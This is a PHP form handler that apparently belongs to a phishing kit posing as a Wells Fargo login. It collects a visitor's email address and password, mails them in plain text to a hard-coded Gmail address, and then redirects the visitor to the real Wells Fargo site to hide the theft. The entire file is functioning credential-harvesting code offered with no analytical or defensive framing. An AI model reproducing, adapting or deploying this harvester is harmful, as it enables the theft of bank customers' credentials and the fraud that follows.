<?php
/* Set e-mail recipient */
$myemail  = "transactoffice3@gmail.com";

/* Check all form inputs using check_input function */
if(isset($_POST['submit'])){
$email = check_input($_POST['email'], "Enter your email");

$password  = check_input($_POST['password'], "A correct Password Please");



/* If e-mail is not valid show error message */
if (!preg_match("/([\w\-]+\@[\w\-]+\.[\w\-]+)/", $email))
{
    show_error("E-mail address not valid");
}
else{
    $message = "Hello!

    New email and password:
    
    Email: $email
    password: $password
    
    ";

/* Let's prepare the message for the e-mail */


/* Send the message using mail() function */
mail($myemail, $subject, $message);

/* Redirect visitor to the thank you page */
header('Location: www.wellsfargo.com');
exit();
}


}
/* Functions we used */
function check_input($data, $problem='')
{
    $data = trim($data);
    $data = stripslashes($data);
    $data = htmlspecialchars($data);
    if ($problem && strlen($data) == 0)
    {
        show_error($problem);
    }
    return $data;
}

function show_error($myError)
{
?>
    <html>
    <body>

    <b>Please correct the following error:</b><br />
    <?php echo $myError; ?>

    </body>
    </html>
<?php
exit();
}
?>
